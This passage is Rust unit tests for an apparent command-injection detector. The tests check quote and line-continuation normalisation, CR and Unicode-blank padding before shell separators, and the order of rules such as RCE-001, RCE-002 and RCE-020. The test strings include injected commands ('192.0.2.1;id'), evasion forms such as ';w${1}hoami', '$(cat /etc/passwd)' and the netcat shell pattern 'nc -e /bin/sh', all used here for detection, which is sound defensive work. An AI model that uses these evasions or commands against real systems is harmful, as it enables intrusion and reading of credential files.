            (";i\\\nd -a", ";id -a"),
            ("é;w\\\nh''oami ü", "é;whoami ü"),
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), Some(expected), "{value:?}");
        }
        for value in [
            // `${N}` with a leading zero, more than six digits, or a special
            // parameter followed by digits is not an empty expansion here.
            ";w${0}hoami",
            ";w${01}hoami",
            ";w${1234567}hoami",
            ";w${@1}hoami",
            ";w${x}hoami",
            // An empty pair with no word byte next to it.
            "Use \"\" for empty",
            "\"\",\"\"",
            "x = '' ;",
            // A backslash not followed by a line feed.
            "C:\\dir\r\nnext",
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), None, "{value:?}");
        }
    }

    /// The joins and the quote removal of [`without_split_quotes`] run in one
    /// scan; the result is the same as running the joins over the whole value
    /// first and the quote removal over what they leave.
    #[test]
    fn one_scan_equals_joins_then_quote_removal() {
        /// The joins alone: backslash-newline, and an empty pair next to a
        /// word byte (in the text before any join).
        fn joined(value: &str) -> String {
            let bytes = value.as_bytes();
            let word_at = |k: Option<usize>| k.and_then(|k| bytes.get(k)).copied().is_some_and(is_shell_word);
            let mut drop = Vec::new();
            let mut at = 0;
            while let Some(&b) = bytes.get(at) {
                let len = match (b, bytes.get(at + 1)) {
                    (b'\\', Some(b'\n')) => 2,
                    (b'"', Some(b'"')) | (b'\'', Some(b'\''))
                        if word_at(at.checked_sub(1)) || word_at(Some(at + 2)) =>
                    {
                        2
                    }
                    _ => 0,
                };
                drop.extend(at..at + len);
                at += len.max(1);
            }
            without_offsets(value, &drop)
        }
        /// Quote removal alone, a word at a time, as before the joins.
        fn unquoted(value: &str) -> String {
            let bytes = value.as_bytes();
            let mut drop = Vec::new();
            let mut offset = 0;
            for word in bytes.split(|&b| !(is_shell_word(b) || is_shell_quoting(b))) {
                let word: Vec<(usize, u8)> = word.iter().enumerate().map(|(k, &b)| (offset + k, b)).collect();
                split_quoting(&word, &mut Vec::new(), &mut drop);
                offset += word.len() + 1;
            }
            without_offsets(value, &drop)
        }

        let alphabet = ["w", "h", "o", "1", "_", "\\", "\n", "\"", "'", "^", ";", " ", "é"];
        let mut seed = 0x0B55_B000_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % 1024).unwrap() % below
        };
        for _ in 0..50_000 {
            let len = next(13);
            let value: String = (0..len)
                .filter_map(|_| alphabet.get(next(alphabet.len())).copied())
                .collect();
            let reference = unquoted(&joined(&value));
            let fused = without_split_quotes(&value).unwrap_or_else(|| value.clone());
            assert_eq!(fused, reference, "{value:?}");
        }
    }

    /// Shape 7's gate admits every value the pattern can match: each member of
    /// `[^\S \t\n]` is a CR, VT or FF or a non-ASCII character.
    #[test]
    fn padded_separator_gate_admits_every_blank_of_shape_7() {
        let blank = Regex::new(r"\A[^\S \t\n]\z").unwrap();
        for b in 0..0x80_u8 {
            let c = char::from(b);
            if blank.is_match(c.encode_utf8(&mut [0; 4])) {
                assert!(matches!(b, b'\r' | 0x0b | 0x0c), "ASCII blank {b:#04x}");
            }
        }
        for value in ["1\r;id", "1\x0b;id", "1\x0c|id", "1\u{a0}&&id", "1\u{3000}`id`"] {
            assert!(Rce001::may_hold_a_padded_separator(value), "{value:?}");
        }
        // No separator, or no such blank.
        for value in ["1\r\nid", "1\u{a0}id", "1 ;id", "1\t&&id", "1\n|id"] {
            assert!(!Rce001::may_hold_a_padded_separator(value), "{value:?}");
        }
    }

    /// A bare CR in front of the separator: a shell reads it as part of the
    /// word before the separator, then runs the command.
    #[test]
    fn cr_before_the_separator_is_detected() {
        for body in [
            "192.0.2.1\r;id",
            "192.0.2.1\r&&id",
            "192.0.2.1\r||id",
            "192.0.2.1\r`id`",
            "192.0.2.1\r|id",
            "192.0.2.1\r; id",
            "192.0.2.1\r;id -a",
            "192.0.2.1\r;cat -n x",
            "192.0.2.1\r\r;cat -n x",
            "192.0.2.1\r;chmod -x x",
            "192.0.2.1\r&& uname -a",
            "192.0.2.1\r&&'whoami'",
            "192.0.2.1\r;whoami",
            "example.invalid\r;id",
            "host\r;id",
            "host\r; id",
            "192.0.2.1\r;\nid",
            "192.0.2.1\r&\nid",
            "192.0.2.1\r \t;id",
            "192.0.2.1 \r;id",
            "x=1\r;id",
            "{\"h\":\"192.0.2.1\r;id\"}",
        ] {
            assert_eq!(rule_of("", body).as_deref(), Some("RCE-001"), "{body:?}");
        }
        // RCE-007 lists `echo` and takes the CR in front of `&&` itself.
        assert_eq!(rule_of("", "192.0.2.1\r&& echo x").as_deref(), Some("RCE-007"));
    }

    /// A Unicode blank, VT or FF in front of the separator behind a value-like
    /// head, then blanks after the separator or a pipe.
    #[test]
    fn unicode_blank_before_the_separator_behind_a_value_is_detected() {
        for body in [
            "192.0.2.1\u{a0}; id",
            "192.0.2.1\u{a0};\tid",
            "192.0.2.1\u{a0}&& id",
            "192.0.2.1\x0b; id",
            "192.0.2.1\x0c| id",
            "192.0.2.1\u{3000}&& id",
            "192.0.2.1\u{202f};  id",
            "192.0.2.1\u{a0}|id",
            "192.0.2.1\u{a0}| id",
            "192.0.2.1\u{a0}|whoami",
            "192.0.2.1\t\u{a0};id",
            "192.0.2.1\u{a0}\t;id",
            "192.0.2.1\u{a0} ;id",
            "192.0.2.1 \u{a0};id",
            "example.invalid\u{a0}; id",
            "x=192.0.2.1\u{a0}; id -a",
            "/srv/app\u{a0}; uname -a",
        ] {
            assert_eq!(rule_of("", body).as_deref(), Some("RCE-001"), "{body:?}");
        }
    }

    /// The shell-empty forms and line continuations, through the copy.
    #[test]
    fn shell_empty_forms_and_continuations_are_detected() {
        for body in [
            "192.0.2.1;$1 id",
            "192.0.2.1;$1   id",
            "192.0.2.1;$9\tid",
            "192.0.2.1;$1 whoami",
            "192.0.2.1;$1;id",
            "192.0.2.1&&$1 id",
            "192.0.2.1;w$!hoami",
            "192.0.2.1;$!id",
            "192.0.2.1;\"$1\"id",
            "192.0.2.1;\"$1\"whoami",
            "192.0.2.1;\"$@\"id",
            "192.0.2.1;\"\"id",
            "192.0.2.1;''id",
            "192.0.2.1;\"\"whoami",
            "192.0.2.1;${1}whoami",
            "192.0.2.1;w${1}hoami",
            "192.0.2.1;w${10}hoami",
            "192.0.2.1;\\\nid",
            "192.0.2.1\\\n;id",
            "192.0.2.1;w\\\nhoami",
            "192.0.2.1;i\\\nd -a",
        ] {
            assert_eq!(rule_of("", body).as_deref(), Some("RCE-001"), "{body:?}");
        }
    }

    /// CRLF text, French typography with a word head, and text that holds the
    /// shell-empty forms without an injection.
    #[test]
    fn crlf_text_and_shell_empty_lookalikes_stay_clean() {
        for body in [
            "Hello world;\r\nid card attached\r\n",
            "Line one\r\n; id est\r\n",
            "a;b\r\n;id\r\n",
            "total=42\r\n;id\r\n",
            "x=1\r\n&& echo\r\n",
            "v1.2\r\n\r\n; cat\r\n",
            "Total: 5;\r\nid: 7\r\n",
            "\"x\";\"id\"\r\n\"1\";\"cat\"\r\n",
            "item 1 | id\r\nitem 2 | ls\r\n",
            "1|2\r\n|id|\r\n",
            "--b\r\nContent-Disposition: form-data; name=\"id\"\r\n\r\nid\r\n--b--\r\n",
            "Bonjour\u{a0}; cat est un chat",
            "Price $5 each",
            "cost $1; id=7",
            "Pay $1 id card",
            "$1,000;id=4",
            r#"{"q":"$1 cat"}"#,
            "$1 ls",
            "x=\"\"; id=1",
            "./configure \\\n  --prefix=/usr \\\n  && make\n",
            "docker run \\\n  --rm \\\n  example/x:1 id\n",
            "a\\\n;b",
            "die \"open: $!\";",
            "val=$!;id=9",
            "echo \"$1\" | cut -d, -f1",
            "sed -e \"s/a/$1/\" ; id=3",
        ] {
            assert!(rule_of("", body).is_none(), "text must not fire: {body:?}");
        }
    }

    /// RCE-002 runs outside the set, yet reports ahead of every higher rule
    /// and behind RCE-001, as it did in the set.
    #[test]
    fn command_substitution_keeps_its_place_in_the_rule_order() {
        let check = RceCheck::new();
        let rule = |value: &str| check.scan_target("body", value).and_then(|d| d.rule_id);
        assert_eq!(rule("$(id)").as_deref(), Some("RCE-002"));
        assert_eq!(rule("x=$(cat /etc/passwd)").as_deref(), Some("RCE-002"));
        assert_eq!(rule("1;id $(x)").as_deref(), Some("RCE-001"));
        assert_eq!(rule("x=/etc/passwd").as_deref(), Some("RCE-004"));
        assert_eq!(check.matched_rules("1;id $(x)"), [0, 1]);
        assert_eq!(check.matched_rules("x=$(cat /etc/passwd)"), [1, 3]);
    }

    /// RCE-020 runs outside the set, yet reports behind every lower rule and
    /// ahead of RCE-021, as it did in the set.
    #[test]
    fn netcat_keeps_its_place_in_the_rule_order() {
        let check = RceCheck::new();
        let rule = |value: &str| check.scan_target("body", value).and_then(|d| d.rule_id);
        assert_eq!(rule("nc -e /bin/sh").as_deref(), Some("RCE-020"));
        assert_eq!(rule("nc -e /etc/passwd").as_deref(), Some("RCE-004"));
        assert_eq!(rule("nc -l 4444; sh -c id").as_deref(), Some("RCE-020"));
        assert_eq!(rule("run sh -c id").as_deref(), Some("RCE-021"));
        assert_eq!(check.matched_rules("nc -e /etc/passwd"), [3, 19]);
        assert_eq!(check.matched_rules("nc -l 4444; sh -c id"), [19, 20]);
    }
}
